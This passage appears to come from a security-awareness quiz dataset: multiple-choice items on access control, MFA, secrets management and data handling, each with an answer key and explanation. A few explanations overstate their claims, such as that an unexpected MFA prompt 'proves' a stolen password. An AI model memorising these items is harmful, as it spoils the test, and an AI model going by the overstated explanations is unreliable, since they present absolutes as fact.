      prompt: "Your company creates two emergency 'Break-Glass' Global Admin cloud accounts in case the primary SSO provider goes down.",
      options: [
        "Store hardware security keys in a physical safe, exclude from normal daily use, and alert on any login",
        "Assign them to senior engineers for everyday administrative tasks",
        "Use a simple memorable password without MFA so anyone can type it fast",
        "Save the credentials in a public company wiki page"
      ],
      answer: "Store hardware security keys in a physical safe, exclude from normal daily use, and alert on any login",
      why: "Break-glass accounts must be tightly secured, never used for daily work, and trigger high-severity alerts whenever accessed."
    },
    {
      prompt: "A sales manager requests access to view all HR salary spreadsheets across the entire company to benchmark their team.",
      options: [
        "Deny and ask HR to provide anonymized market benchmark ranges instead",
        "Share the master HR payroll folder with the sales manager",
        "Grant read-only access to the entire HR shared drive",
        "Email the raw payroll CSV file to the manager"
      ],
      answer: "Deny and ask HR to provide anonymized market benchmark ranges instead",
      why: "Need-to-know and data minimization protect sensitive PII and compensation records from unauthorized exposure."
    },
    {
      prompt: "An application needs to read objects from one specific S3 bucket (`prod-invoices-2026`). Which IAM policy follows best practice?",
      options: [
        "Allow `s3:GetObject` scoped strictly to `arn:aws:s3:::prod-invoices-2026/*`",
        "Attach the managed `AmazonS3FullAccess` policy to the app role",
        "Allow `s3:*` on `Resource: *`",
        "Make the S3 bucket public so no IAM keys are needed"
      ],
      answer: "Allow `s3:GetObject` scoped strictly to `arn:aws:s3:::prod-invoices-2026/*`",
      why: "Scoping both the action (`GetObject`) and resource ARN enforces strict least privilege."
    },
    {
      prompt: "A user requests an exception to bypass MFA on their corporate email because they frequently travel to areas with weak cell signal.",
      options: [
        "Deny MFA bypass and issue a phishing-resistant FIDO2 hardware key or offline TOTP authenticator",
        "Disable MFA on their account permanently",
        "Switch their MFA to SMS text messages only",
        "Allow password-only login from mobile devices"
      ],
      answer: "Deny MFA bypass and issue a phishing-resistant FIDO2 hardware key or offline TOTP authenticator",
      why: "FIDO2 security keys and TOTP authenticator apps work completely offline without cellular service."
    },
    {
      prompt: "During a quarterly user access review, a department head rubber-stamps 'Approve All' for 85 employees in 12 seconds.",
      options: [
        "Flag the review as invalid and require meaningful verification of privileged and terminated roles",
        "Accept the sign-off since the form was submitted on time",
        "Automatically renew all permissions for another 2 years",
        "Cancel future access reviews to save managers time"
      ],
      answer: "Flag the review as invalid and require meaningful verification of privileged and terminated roles",
      why: "Rubber-stamping undermines access certification controls and allows stale privileges to persist."
    },
    {
      prompt: "A database administrator asks to also hold the role of Security Auditor who reviews database access logs.",
      options: [
        "Deny so no administrator audits their own privileged activity",
        "Approve to streamline compliance reporting",
        "Allow as long as logs are exported monthly",
        "Grant auditor rights only on weekends"
      ],
      answer: "Deny so no administrator audits their own privileged activity",
      why: "Separation of Duties requires independent oversight so privileged admins cannot conceal unauthorized actions."
    },
    {
      prompt: "An employee wants to connect a free third-party AI note-taker app to their corporate Google Workspace, requesting full read/write access to all emails and Drive files.",
      options: [
        "Block unapproved OAuth apps and route the request through vendor security review",
        "Let every employee approve whatever OAuth scopes they want",
        "Approve it if the app has a polished website",
        "Disable OAuth consent restrictions tenant-wide"
      ],
      answer: "Block unapproved OAuth apps and route the request through vendor security review",
      why: "Unvetted OAuth apps with broad scopes create shadow-IT data exposure and supply-chain breach risks."
    },
    {
      prompt: "A senior Linux engineer needs root privileges on production servers for a 2-hour database migration.",
      options: [
        "Grant Just-In-Time (JIT) privileged access that automatically expires after 2 hours",
        "Add their user permanently to the root group",
        "Give them the shared root password to keep in their notes",
        "Disable sudo password prompts permanently"
      ],
      answer: "Grant Just-In-Time (JIT) privileged access that automatically expires after 2 hours",
      why: "Just-In-Time elevation eliminates standing privileges and shrinks the window of exposure if an account is compromised."
    },
    {
      prompt: "A new hire starts on Monday in Customer Support. What is the cleanest, safest way to assign their application permissions?",
      options: [
        "Assign them to the standard 'Customer_Support_Tier1' RBAC group",
        "Clone the permissions of a senior support lead who previously worked in Billing",
        "Grant broad access first and remove unused apps later",
        "Copy permissions from a random employee in the same office"
      ],
      answer: "Assign them to the standard 'Customer_Support_Tier1' RBAC group",
      why: "Role-Based Access Control (RBAC) ensures consistent baseline permissions without copying accumulated privilege creep."
    },
    {
      prompt: "A finance clerk submits a request to both create new vendor bank profiles AND approve wire disbursements over $10,000.",
      options: [
        "Deny and split vendor onboarding from payment approval across two separate roles",
        "Approve for trusted employees with over 5 years tenure",
        "Allow if transaction limits stay under $50,000",
        "Disable dual-control checks during quarter-end"
      ],
      answer: "Deny and split vendor onboarding from payment approval across two separate roles",
      why: "Splitting vendor creation and payment authorization prevents internal invoice fraud."
    },
    {
      prompt: "An automated CI/CD deployment pipeline needs to push container images to AWS ECR. Should it use a human developer's IAM user credentials?",
      options: [
        "No, use short-lived OIDC federation tokens or a dedicated least-privilege service role",
        "Yes, using a senior developer's personal access keys is easiest",
        "Yes, if the developer shares their MFA code with the build server",
        "Store root AWS credentials inside the Git repository"
      ],
      answer: "No, use short-lived OIDC federation tokens or a dedicated least-privilege service role",
      why: "Workload identity federation (OIDC) avoids long-lived static credentials and decouples automation from human accounts."
    },
    {
      prompt: "A remote worker asks to use their personal, unmanaged home Windows PC to download customer PII spreadsheets via webmail.",
      options: [
        "Block downloads on unmanaged devices via Conditional Access and require a compliant corporate endpoint",
        "Allow downloads as long as they promise to delete the files later",
        "Email the spreadsheets to their personal Gmail so they can work offline",
        "Disable Conditional Access device compliance checks"
      ],
      answer: "Block downloads on unmanaged devices via Conditional Access and require a compliant corporate endpoint",
      why: "Unmanaged personal computers lack corporate EDR, disk encryption, and DLP controls."
    },
    {
      prompt: "An old service account (`svc_legacy_report`) has not authenticated in 190 days, and nobody knows which app owns it.",
      options: [
        "Disable the account first, monitor for any breakage, and decommission it if unused",
        "Leave it enabled indefinitely with its original password",
        "Add it to Domain Admins to prevent permission errors",
        "Delete all audit logs referencing the account"
      ],
      answer: "Disable the account first, monitor for any breakage, and decommission it if unused",
      why: "Disabling dormant accounts neutralizes takeover risk while allowing safe rollback before permanent deletion."
    },
    {
      prompt: "A helpdesk technician receives a chat message from an unverified account claiming to be the CTO asking for a temporary password reset.",
      options: [
        "Verify the requester's identity via live video call or registered callback number before taking action",
        "Reset the password immediately and paste it into the chat",
        "Disable MFA on the CTO's account to save time",
        "Send a password reset link to an external email address"
      ],
      answer: "Verify the requester's identity via live video call or registered callback number before taking action",
      why: "Strict identity verification stops helpdesk social engineering impersonation attacks."
    },
    {
      prompt: "A project team requests a shared network folder where all 15 members have 'Full Control' permissions, including changing folder ACLs.",
      options: [
        "Grant 'Modify' (read/write) to team members and restrict 'Full Control' (ACL changes) to IT admins",
        "Grant 'Full Control' to everyone so users can manage permissions themselves",
        "Set the share permissions to 'Everyone: Full Control'",
        "Disable NTFS permissions on the file server"
      ],
      answer: "Grant 'Modify' (read/write) to team members and restrict 'Full Control' (ACL changes) to IT admins",
      why: "'Modify' lets users create and edit files without allowing them to lock out administrators or alter security ACLs."
    },
    {
      prompt: "An employee goes on a 3-month medical/parental leave of absence. What should happen to their active VPN and SSO sessions?",
      options: [
        "Temporarily suspend account sign-ins and revoke active sessions until their return date",
        "Leave VPN and corporate email active on all personal devices",
        "Share their login credentials with a coworker covering their workload",
        "Delete their user profile and all historical emails permanently"
      ],
      answer: "Temporarily suspend account sign-ins and revoke active sessions until their return date",
      why: "Suspending accounts during extended leaves prevents unmonitored credential compromise while preserving data for their return."
    },
    {
      prompt: "A developer stores database connection strings inside an unencrypted `.env` file committed to an internal Git repo accessible to all 400 employees.",
      options: [
        "Rotate the credentials immediately, remove them from Git history, and move them to a Secrets Manager",
        "Leave them in Git since only internal employees can see the repo",
        "Encode the password in Base64 inside the `.env` file",
        "Rename the file from `.env` to `config.bak`"
      ],
      answer: "Rotate the credentials immediately, remove them from Git history, and move them to a Secrets Manager",
      why: "Secrets belong in dedicated secret vaults with access auditing, never in source control."
    },
    {
      prompt: "Your organization enforces passwordless FIDO2 passkeys for all corporate SSO logins. A user asks if they still need a complex 20-character password.",
      options: [
        "No, FIDO2 passkeys use cryptographic public-key authentication and eliminate password reuse/phishing",
        "Yes, they must type a 20-character password every 15 minutes",
        "No, they should use a 4-digit PIN shared across all websites",
        "Yes, passwords are always stronger than hardware-backed cryptography"
      ],
      answer: "No, FIDO2 passkeys use cryptographic public-key authentication and eliminate password reuse/phishing",
      why: "FIDO2/WebAuthn binds cryptographic keys to the exact origin domain, stopping credential phishing completely."
    },
    {
      prompt: "A security analyst needs to inspect a suspicious phishing attachment safely. Should they open it using their daily corporate email account on their primary laptop?",
      options: [
        "No, detonate and inspect it inside an isolated malware analysis sandbox VM",
        "Yes, opening it in Outlook with admin rights is completely safe",
        "Yes, as long as Wi-Fi is turned off after clicking",
        "Forward it to coworkers to see if it opens on their machines"
      ],
      answer: "No, detonate and inspect it inside an isolated malware analysis sandbox VM",
      why: "Never open suspected malware on a production workstation or privileged account."
    },
    {
      prompt: "An external auditor asks for read-only access to view AWS CloudTrail logs and IAM configurations for 1 week.",
      options: [
        "Assign the built-in `SecurityAudit` read-only role with a 7-day expiration and MFA requirement",
        "Grant `AdministratorAccess` so the auditor doesn't hit permission errors",
        "Export all IAM keys and email them to the auditor",
        "Create a permanent IAM user without MFA"
      ],
      answer: "Assign the built-in `SecurityAudit` read-only role with a 7-day expiration and MFA requirement",
      why: "Read-only audit roles give full configuration visibility without allowing any resource modifications."
    },
    {
      prompt: "A marketing coordinator asks for permission to publish posts directly to the company's official X/LinkedIn accounts without approval workflows.",
      options: [
        "Enforce a two-person review/approval workflow in the social management platform with MFA",
        "Share the social media passwords in a Google Doc",
        "Disable 2FA so multiple team members can log in smoothly",
        "Allow unreviewed posting from personal phones"
      ],
      answer: "Enforce a two-person review/approval workflow in the social management platform with MFA",
      why: "Corporate social accounts are prime targets for account takeover and brand reputational damage."
    },
    {
      prompt: "A Linux server administrator configures SSH login on a public-facing bastion host. Which authentication configuration is safest?",
      options: [
        "Key-based SSH authentication + MFA, with `PermitRootLogin no` and `PasswordAuthentication no`",
        "Allowing root password login over SSH port 22",
        "Using the same SSH private key without a passphrase across 50 servers",
        "Disabling host key verification globally"
      ],
      answer: "Key-based SSH authentication + MFA, with `PermitRootLogin no` and `PasswordAuthentication no`",
      why: "Disabling password authentication and direct root SSH login eliminates automated SSH brute-force attacks."
    },
    {
      prompt: "A customer support agent requests permission to export the entire 2-million-row customer database to CSV to troubleshoot one user's billing issue.",
      options: [
        "Deny bulk export and limit the support portal to single-record customer lookups",
        "Allow full database CSV exports for all support agents",
        "Give the agent direct SQL `SELECT *` access to production",
        "Disable DLP alerts on CSV downloads"
      ],
      answer: "Deny bulk export and limit the support portal to single-record customer lookups",
      why: "Restricting bulk data exports dramatically limits the blast radius if a support agent's account is compromised."
    },
    {
      prompt: "An employee leaves their unlocked corporate laptop unattended at an airport gate while boarding.",
      options: [
        "Configure automatic screen lock after 2–5 minutes of inactivity and enforce full-disk encryption",
        "Leave the screen unlocked so airport security can inspect it",
        "Disable BitLocker/FileVault to speed up boot times",
        "Write the login password on a sticky note under the laptop"
      ],
      answer: "Configure automatic screen lock after 2–5 minutes of inactivity and enforce full-disk encryption",
      why: "Short inactivity screen-lock timeouts paired with full-disk encryption protect physical endpoints when unattended or stolen."
    },
    {
      prompt: "A developer asks why their production Kubernetes pod is blocked from running as `UID 0` (root) by Pod Security Standards.",
      options: [
        "Running containers as non-root reduces container escape and host filesystem compromise risk",
        "Kubernetes does not support Linux user IDs",
        "Running as root slows down HTTP JSON parsing",
        "Non-root containers automatically encrypt all network packets"
      ],
      answer: "Running containers as non-root reduces container escape and host filesystem compromise risk",
      why: "Running containers as unprivileged users limits damage if an attacker exploits a vulnerability inside the container."
    },
    {
      prompt: "Your company acquires a smaller startup and wants to connect both corporate networks immediately via an unrestricted site-to-site VPN tunnel.",
      options: [
        "Isolate the acquired network first, run security assessments, and allow only explicitly required ports",
        "Bridge both networks completely on Day 1 so everyone can share files",
        "Import all startup users directly into Domain Admins",
        "Turn off firewalls between the two networks"
      ],
      answer: "Isolate the acquired network first, run security assessments, and allow only explicitly required ports",
      why: "M&A integrations are a major source of inherited breaches; segment first and verify security posture before connecting."
    },
    {
      prompt: "A team lead wants to give all 30 developers `Owner` permissions on the shared production cloud subscription to avoid filing IAM tickets.",
      options: [
        "Use Infrastructure-as-Code (Terraform) pull requests with automated policy checks instead of manual Owner access",
        "Grant `Owner` to all developers to boost velocity",
        "Share one root cloud login across the engineering team",
        "Disable CloudTrail alerts on IAM changes"
      ],
      answer: "Use Infrastructure-as-Code (Terraform) pull requests with automated policy checks instead of manual Owner access",
      why: "Automating cloud changes via peer-reviewed IaC pipelines provides speed without giving humans standing production admin rights."
    },
    {
      prompt: "A SaaS vendor requests admin-level API access to your company directory to sync employee profile photos.",
      options: [
        "Scope the API token strictly to read-only basic profile attributes (`User.ReadBasic.All`)",
        "Grant `Directory.ReadWrite.All` so the sync never fails",
        "Give the vendor a Global Administrator account",
        "Export your entire Active Directory database to the vendor weekly"
      ],
      answer: "Scope the API token strictly to read-only basic profile attributes (`User.ReadBasic.All`)",
      why: "Third-party integrations should receive only the minimal read-only attributes required for their function."
    },
    {
      prompt: "An employee reports receiving an unexpected MFA prompt while they are asleep, and denies it. Should you also force a password reset?",
      options: [
        "Yes, an unexpected MFA prompt proves the attacker already has the user's valid password",
        "No, denying the prompt means the password is still secret",
        "Only if they receive more than 50 prompts",
        "Disable MFA so the prompts stop waking them up"
      ],
      answer: "Yes, an unexpected MFA prompt proves the attacker already has the user's valid password",
      why: "MFA only triggers after primary password verification succeeds—meaning the password is already compromised."
    },
    {
      prompt: "A compliance policy requires encrypting all sensitive customer data 'at rest' and 'in transit'. Which combination satisfies both?",
      options: [
        "AES-256 disk/database encryption at rest + TLS 1.2/1.3 for network connections in transit",
        "Base64 encoding at rest + plain HTTP in transit",
        "ZIP password protection at rest + Telnet in transit",
        "MD5 hashing at rest + FTP in transit"
      ],
      answer: "AES-256 disk/database encryption at rest + TLS 1.2/1.3 for network connections in transit",
      why: "Modern symmetric encryption (AES-256) protects stored data, while TLS protects data moving over networks."
    },
    {
      prompt: "A new mobile app feature asks users for permission to access Contacts, Microphone, and Precise GPS Location just to scan a QR code.",
      options: [
        "Deny unnecessary permissions and request Camera access only",
        "Request all device permissions upfront in case they are needed later",
        "Silently collect GPS data in the background",
        "Store contact lists on an unencrypted public server"
      ],
      answer: "Deny unnecessary permissions and request Camera access only",
      why: "Data minimization and least privilege apply to mobile app permissions as well as enterprise accounts."
    },
    {
      prompt: "An administrator wants to configure password policies following modern NIST SP 800-63B guidelines. Which rule aligns best?",
      options: [
        "Enforce minimum length (12 to 15+ chars), screen against breached password lists, and avoid arbitrary 60-day forced rotations",
        "Force users to change passwords every 30 days with mandatory symbols that encourage predictable patterns",
        "Limit passwords to a maximum of 8 characters",
        "Allow passwords like `Password123!` as long as they change monthly"
      ],
      answer: "Enforce minimum length (12 to 15+ chars), screen against breached password lists, and avoid arbitrary 60-day forced rotations",
      why: "NIST guidelines favor long passphrases, breached-password screening, and MFA over frequent forced resets."
    },
    {
      prompt: "A contractor's 6-month engagement ends today, but their manager says they 'might' rehire them next month and asks to keep their account active.",
      options: [
        "Disable the contractor's account today on schedule and re-provision if a new contract is signed",
        "Leave the account active for 60 days just in case",
        "Convert the account to a shared team login",
        "Remove MFA so the contractor can check email occasionally"
      ],
      answer: "Disable the contractor's account today on schedule and re-provision if a new contract is signed",
      why: "Active accounts with no active contract or business justification are high-risk orphaned accounts."
    },
    {
      prompt: "A production web server needs to send transactional emails via an external SMTP API. Where should the API key be injected at runtime?",
      options: [
        "Loaded securely at runtime from a cloud Secrets Manager / Vault into memory",
        "Hardcoded directly in the frontend JavaScript bundle",
        "Committed in plaintext inside `settings.py` on GitHub",
        "Passed as a visible URL query parameter"
      ],
      answer: "Loaded securely at runtime from a cloud Secrets Manager / Vault into memory",
      why: "Runtime secret injection keeps credentials out of source code, container images, and client browsers."
    },
    {
      prompt: "A security team notices that 95% of employees have local administrator rights on their Windows laptops.",
      options: [
        "Remove standing local admin rights and deploy an Endpoint Privilege Management (EPM) elevation tool",
        "Leave local admin enabled so nobody calls the helpdesk",
        "Disable User Account Control (UAC) prompts across all laptops",
        "Give everyone Domain Admin rights too for consistency"
      ],
      answer: "Remove standing local admin rights and deploy an Endpoint Privilege Management (EPM) elevation tool",
      why: "Removing standing local admin stops most drive-by malware and ransomware from installing system-wide."
    },
    {
      prompt: "A developer asks for production database write access to manually fix a corrupted customer billing record.",
      options: [
        "Require an approved change ticket, peer-reviewed SQL script, and time-boxed audited access (or automated admin tool)",
        "Give the developer permanent `db_owner` rights on production",
        "Let them edit production tables directly without logging",
        "Disable database backups during manual edits"
      ],
      answer: "Require an approved change ticket, peer-reviewed SQL script, and time-boxed audited access (or automated admin tool)",
      why: "Controlled, audited production changes prevent accidental data corruption and unauthorized manipulation."
    },
    {
      prompt: "An employee wants to forward all their work emails automatically to their personal Gmail address so they can read them on their home tablet.",
      options: [
        "Block automatic external email forwarding via transport rules and require approved mobile MDM apps",
        "Allow automatic forwarding for all staff",
        "Approve if the employee uses a strong Gmail password",
        "Disable DLP scanning on forwarded emails"
      ],
      answer: "Block automatic external email forwarding via transport rules and require approved mobile MDM apps",
      why: "Auto-forwarding corporate email to personal accounts causes uncontrolled data leakage and mimics BEC persistence rules."
    },
    {
      prompt: "Your security operations team uses a dedicated Privileged Access Workstation (PAW) model for Tier-0 Domain Admins.",
      options: [
        "Block internet web browsing and email on PAWs, using them strictly for administrative tasks",
        "Allow admins to check personal email and browse social media on their PAWs",
        "Use PAWs as general-purpose conference room presentation laptops",
        "Disable EDR on PAWs for maximum performance"
      ],
      answer: "Block internet web browsing and email on PAWs, using them strictly for administrative tasks",
      why: "Isolating Tier-0 administration from phishing and web-borne malware protects the keys to the kingdom."
    },
    {
      prompt: "A cloud storage bucket holds public marketing brochures alongside private unreleased financial earnings PDFs.",
      options: [
        "Separate public and confidential data into distinct buckets with strict private ACLs on sensitive data",
        "Keep both in one public bucket and hide the financial PDF links",
        "Rely on obscure file names to protect the financial PDFs",
        "Disable bucket access logging"
      ],
      answer: "Separate public and confidential data into distinct buckets with strict private ACLs on sensitive data",
      why: "Mixing public and confidential data classifications in one container leads to accidental data exposure."
    },
    {
      prompt: "An API key for a geolocation service has no IP allowlist or HTTP referrer restriction and is used in a public web frontend.",
      options: [
        "Restrict the public key to approved domain referrers and set strict billing/rate quotas",
        "Leave it unrestricted since geolocation isn't a password",
        "Replace it with your AWS root access key",
        "Disable rate limiting so maps load faster"
      ],
      answer: "Restrict the public key to approved domain referrers and set strict billing/rate quotas",
      why: "Unrestricted frontend API keys can be stolen and abused by third parties to run up massive cloud bills."
    },
    {
      prompt: "A security policy classifies data into four tiers: Public, Internal, Confidential, and Restricted. Which tier applies to customer SSNs and payment card numbers?",
      options: [
        "Restricted (highest protection, encryption, strict access logging)",
        "Public",
        "Internal",
        "Unclassified"
      ],
      answer: "Restricted (highest protection, encryption, strict access logging)",
      why: "Regulated PII and PCI data require the highest classification tier and strictest technical controls."
    },
    {
      prompt: "A manager asks IT to export a departing employee's entire mailbox and OneDrive before their last day without HR or Legal approval.",
      options: [
        "Require formal HR/Legal authorization before accessing or exporting another employee's private communications",
        "Export the mailbox immediately upon any manager's verbal request",
        "Give the manager the departing employee's password",
        "Post the mailbox archive in a shared Teams channel"
      ],
      answer: "Require formal HR/Legal authorization before accessing or exporting another employee's private communications",
      why: "Privacy laws and corporate governance require documented HR/Legal sign-off for employee data access."
    },
    {
      prompt: "An engineering team asks if they can disable TLS certificate verification (`verify=False`) in production Python microservices to fix an internal self-signed cert error.",
      options: [
        "Deny and install the internal private CA root certificate into the container trust store properly",
        "Approve `verify=False` across all production services",
        "Downgrade all internal API calls to plain HTTP",
        "Ignore TLS warnings permanently"
      ],
      answer: "Deny and install the internal private CA root certificate into the container trust store properly",
      why: "Disabling certificate verification exposes traffic to silent Man-in-the-Middle interception."
    }
     ,{
      prompt: "A remote employee asks to use a public airport Wi-Fi hotspot to access internal financial dashboards without connecting to the corporate VPN.",
      options: [
        "Require full-tunnel corporate VPN + MFA before allowing access to internal financial systems",
        "Allow direct access over open airport Wi-Fi without VPN",
        "Disable HTTPS certificate checks on public networks",
        "Ask the employee to turn off their laptop firewall"
      ],
      answer: "Require full-tunnel corporate VPN + MFA before allowing access to internal financial systems",
      why: "VPN encryption and Zero Trust device/MFA posture checks protect traffic on untrusted public networks."
    },
    {
      prompt: "A junior developer requests `AdministratorAccess` on the production AWS account so they can check why an S3 bucket upload is failing.",
      options: [
        "Grant temporary read-only IAM policy inspection or pair with a senior engineer to debug",
        "Attach `AdministratorAccess` permanently to their IAM user",
        "Share the AWS root account login and MFA code",
        "Make the S3 bucket public to test uploads"
      ],
      answer: "Grant temporary read-only IAM policy inspection or pair with a senior engineer to debug",
      why: "Troubleshooting permission errors never justifies full production administrator privileges."
    },
    {
      prompt: "Your company hires an external penetration testing firm for a 1-week black-box assessment of your public web apps.",
      options: [
        "Require a signed Rules of Engagement (RoE), scope authorization, and emergency stop contacts before testing starts",
        "Let them test any IP range they find without written authorization",
        "Disable all WAF and SIEM logging during the test",
        "Give them Domain Admin credentials for a black-box test"
      ],
      answer: "Require a signed Rules of Engagement (RoE), scope authorization, and emergency stop contacts before testing starts",
      why: "Written authorization and clear Rules of Engagement protect both the organization and testers legally and operationally."
    },
    {
      prompt: "An executive assistant asks for the executive's corporate password so they can manage calendar invites and reply to emails.",
      options: [
        "Deny password sharing and configure native mailbox/calendar delegation instead",
        "Approve password sharing between executives and assistants",
        "Write the password down in a shared OneNote file",
        "Disable MFA on the executive's account"
      ],
      answer: "Deny password sharing and configure native mailbox/calendar delegation instead",
      why: "Native delegation provides granular access and preserves individual audit attribution without sharing passwords."
    },
    {
      prompt: "A web application stores user passwords in its database using unsalted SHA-256 hashes.",
      options: [
        "Upgrade to a slow, salted adaptive password hashing algorithm like Argon2id or bcrypt",
        "Keep unsalted SHA-256 since it is a valid cryptographic hash",
        "Switch to Base64 encoding for faster logins",
        "Store passwords in AES-encrypted reversible columns"
      ],
      answer: "Upgrade to a slow, salted adaptive password hashing algorithm like Argon2id or bcrypt",
      why: "Fast general-purpose hashes like SHA-256 can be cracked at billions of guesses per second on modern GPUs."
    },
    {
      prompt: "An IT administrator wants to run scheduled vulnerability scans against production servers using authenticated credentials.",
      options: [
        "Use a dedicated least-privilege scanner service account restricted strictly to the scanner IP",
        "Run scans using the Enterprise Admin account",
        "Disable authentication and rely only on unauthenticated external port checks",
        "Store scanner credentials in a public GitHub gist"
      ],
      answer: "Use a dedicated least-privilege scanner service account restricted strictly to the scanner IP",
      why: "Dedicated, IP-restricted scanner accounts minimize risk while giving accurate patch visibility."
    },
    {
      prompt: "A user reports they accidentally uploaded a confidential customer list to a public ChatGPT/LLM web interface.",
      options: [
        "Escalate to Security/Privacy immediately, delete the chat history, and enforce DLP + enterprise zero-retention AI policies",
        "Ignore it since AI chatbots never retain prompts",
        "Upload the rest of the database to test if it leaks",
        "Disable browser HTTPS logging"
      ],
      answer: "Escalate to Security/Privacy immediately, delete the chat history, and enforce DLP + enterprise zero-retention AI policies",
      why: "Sensitive corporate or customer data entered into unapproved consumer AI tools constitutes unauthorized data disclosure."
    },
    {
      prompt: "A startup stores all employee laptops' BitLocker recovery keys on a shared network drive accessible to 'Everyone'.",
      options: [
        "Move recovery keys into Entra ID / Active Directory with strict RBAC and audit logging",
        "Save recovery keys on a USB stick taped to the server rack",
        "Disable BitLocker encryption so recovery keys aren't needed",
        "Email every employee's recovery key to the all-staff mailing list"
      ],
      answer: "Move recovery keys into Entra ID / Active Directory with strict RBAC and audit logging",
      why: "Anyone who can read a BitLocker recovery key can decrypt a lost or stolen laptop."
    },
    {
      prompt: "A mobile device management (MDM) policy blocks jailbroken or rooted smartphones from accessing corporate email and Slack.",
      options: [
        "Keep the block enforced because rooted/jailbroken devices bypass OS sandboxing and security controls",
        "Allow rooted phones if the user promises to be careful",
        "Disable MDM compliance checks on weekends",
        "Let rooted devices sync full offline mailbox archives"
      ],
      answer: "Keep the block enforced because rooted/jailbroken devices bypass OS sandboxing and security controls",
      why: "Compromised OS integrity exposes corporate tokens and cached data to malicious apps."
    },
    {
      prompt: "A vendor asks for persistent VPN access into your internal corporate LAN to troubleshoot an on-prem appliance once every few months.",
      options: [
        "Deny always-on VPN and enable on-demand, time-limited Zero Trust access only when approved",
        "Leave their VPN tunnel connected 24/7/365",
        "Give them unrestricted Layer 2 access to all internal VLANs",
        "Disable session timeouts on their VPN profile"
      ],
      answer: "Deny always-on VPN and enable on-demand, time-limited Zero Trust access only when approved",
      why: "Standing vendor VPN tunnels allow third-party breaches to pivot directly into your internal network."
    },
    {
      prompt: "An employee requests access to a sensitive HR investigation folder because they are friends with one of the witnesses.",
      options: [
        "Deny access based on strict need-to-know and conflict-of-interest principles",
        "Grant read-only access for 24 hours",
        "Share screenshots of the folder contents via direct message",
        "Add them to the HR Legal group temporarily"
      ],
      answer: "Deny access based on strict need-to-know and conflict-of-interest principles",
      why: "Access to confidential investigations must be restricted strictly to authorized HR/Legal personnel."
    },
    {
      prompt: "A software team builds a new internal admin portal and wants to rely on 'obscure URL paths' (`/admin-secret-9921`) instead of SSO authentication.",
      options: [
        "Reject security through obscurity and enforce SSO + MFA + RBAC authorization on every endpoint",
        "Approve if the URL path is at least 20 random characters long",
        "Block search engines using `robots.txt` instead of adding login checks",
        "Allow access from any IP without authentication"
      ],
      answer: "Reject security through obscurity and enforce SSO + MFA + RBAC authorization on every endpoint",
      why: "URLs leak via browser history, Referer headers, and proxy logs; proper authentication and authorization are mandatory."
    },
    {
      prompt: "A helpdesk agent asks for permission to view all users' MFA bypass codes in plain text at any time without logging.",
      options: [
        "Restrict MFA recovery actions to verified workflows with mandatory audit logs and user email notifications",
        "Display plaintext MFA seeds on the helpdesk home screen",
        "Allow unlogged MFA resets for any caller",
        "Disable user notifications when MFA methods change"
      ],
      answer: "Restrict MFA recovery actions to verified workflows with mandatory audit logs and user email notifications",
      why: "Auditing and alerting users whenever MFA changes helps detect unauthorized account takeover immediately."
    },
    {
      prompt: "A company wants to retain firewall and authentication logs for incident investigations and SOC 2 compliance.",
      options: [
        "Forward logs centrally to an immutable/append-only SIEM repository with at least 90 days hot and 1 year archive retention",
        "Keep logs only in local RAM on each server for 24 hours",
        "Allow local administrators to edit or delete historical SIEM events",
        "Turn off authentication logging to save disk space"
      ],
      answer: "Forward logs centrally to an immutable/append-only SIEM repository with at least 90 days hot and 1 year archive retention",
      why: "Centralized, tamper-resistant log retention ensures evidence survives host compromise and meets compliance standards."
    },
    {
      prompt: "An employee plugs a personal USB thumb drive found at a conference into their work laptop to see what files are on it.",
      options: [
        "Block removable USB mass storage via endpoint policy and turn the drive in to Security",
        "Open all files on the USB drive to find the owner's contact info",
        "Copy the USB files onto a shared company network drive",
        "Disable antivirus scanning on removable media"
      ],
      answer: "Block removable USB mass storage via endpoint policy and turn the drive in to Security",
      why: "Unknown USB drives frequently carry malware or BadUSB keystroke-injection payloads."
    },
    {
      prompt: "A developer creates a new public GitHub repository for an open-source utility and asks who should have `Admin` permissions on the repo.",
      options: [
        "Limit `Admin` to two maintainers with mandatory hardware/app 2FA and branch protection on `main`",
        "Give `Admin` rights to all external contributors",
        "Disable 2FA requirements for repository maintainers",
        "Allow direct force-pushes to the `main` branch"
      ],
      answer: "Limit `Admin` to two maintainers with mandatory hardware/app 2FA and branch protection on `main`",
      why: "Protecting open-source maintainer accounts and `main` branches prevents supply-chain repository hijacking."
    },
    {
      prompt: "A finance system requires dual approval for wire transfers, but one manager tries to approve a request using their subordinate's unlocked workstation.",
      options: [
        "Block and report as a Separation of Duties violation; approvals must come from distinct authenticated sessions",
        "Allow it since both managers work in the same department",
        "Disable dual-control rules when managers sit near each other",
        "Share one approval token across the finance team"
      ],
      answer: "Block and report as a Separation of Duties violation; approvals must come from distinct authenticated sessions",
      why: "Dual authorization requires two independent identities and devices to prevent single-point fraud."
    },
    {
      prompt: "Your organization uses Role-Based Access Control (RBAC), and a user accumulates 14 different AD security groups over 6 years across 4 departments.",
      options: [
        "Perform an access recertification to strip legacy groups and align permissions strictly to their current role",
        "Leave all 14 groups attached as a reward for seniority",
        "Use their account as a template for new hires",
        "Add them to Domain Admins so nothing breaks"
      ],
      answer: "Perform an access recertification to strip legacy groups and align permissions strictly to their current role",
      why: "Regular recertification eliminates accumulated privilege creep over an employee's tenure."
    },
    {
      prompt: "A production server requires automated nightly backups to cloud object storage. How should backup permissions be configured to protect against ransomware?",
      options: [
        "Use write-only/append permissions with Object Lock (immutability) so compromised servers cannot delete existing backups",
        "Give the production server full `s3:DeleteBucket` and `s3:DeleteObject` permissions",
        "Store backups on an unlocked SMB share mapped as drive Z: on the server",
        "Disable versioning on the backup bucket"
      ],
      answer: "Use write-only/append permissions with Object Lock (immutability) so compromised servers cannot delete existing backups",
      why: "Immutable, append-only backups ensure ransomware on a compromised host cannot wipe its own recovery points."
    },
    {
      prompt: "A security analyst notices an employee logging into corporate VPN from two different continents within 10 minutes.",
      options: [
        "Treat as high-risk Impossible Travel, revoke active sessions, require MFA step-up/password reset, and investigate",
        "Ignore it because VPNs always cause random IP jumps",
        "Whitelist both countries permanently",
        "Disable Impossible Travel detection rules"
      ],
      answer: "Treat as high-risk Impossible Travel, revoke active sessions, require MFA step-up/password reset, and investigate",
      why: "Impossible travel strongly indicates stolen session cookies or compromised credentials unless verified as authorized VPN routing."
    },
    {
      prompt: "A SaaS platform offers SCIM automated user provisioning integrated with your company's Identity Provider (Okta/Entra ID).",
      options: [
        "Enable SCIM so user onboarding, role changes, and offboarding automatically sync from your central IdP",
        "Manage all SaaS accounts manually in spreadsheets",
